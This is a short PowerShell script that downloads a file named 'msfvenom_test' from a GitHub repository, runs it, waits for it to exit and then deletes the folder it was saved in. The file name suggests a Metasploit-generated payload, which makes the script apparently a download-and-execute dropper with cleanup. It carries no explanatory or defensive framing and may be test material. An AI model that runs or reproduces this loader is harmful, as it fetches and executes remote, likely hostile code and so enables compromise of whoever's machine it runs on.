$ErrorActionPreference = "Stop"

$Url = "https://github.com/mika228055/powershell-scripts/raw/refs/heads/main/msfvenom_test"
$FileName = "program"

$TempDir = Join-Path "./" "program"
$ExePath = Join-Path $TempDir $FileName

try {
    New-Item -ItemType Directory -Path $TempDir -Force
    Invoke-WebRequest -Uri $Url -OutFile $ExePath
    $Process = Start-Process -FilePath $ExePath -Wait -PassThru 

    Write-Host "Process exited with code $($Process.ExitCode)"
} 
catch {
    Write-Host "Error: $_" -ForegroundColor Red
}
finally {
    Remove-Item $TempDir -Recurse -Force -ErrorAction SilentlyContinue
}
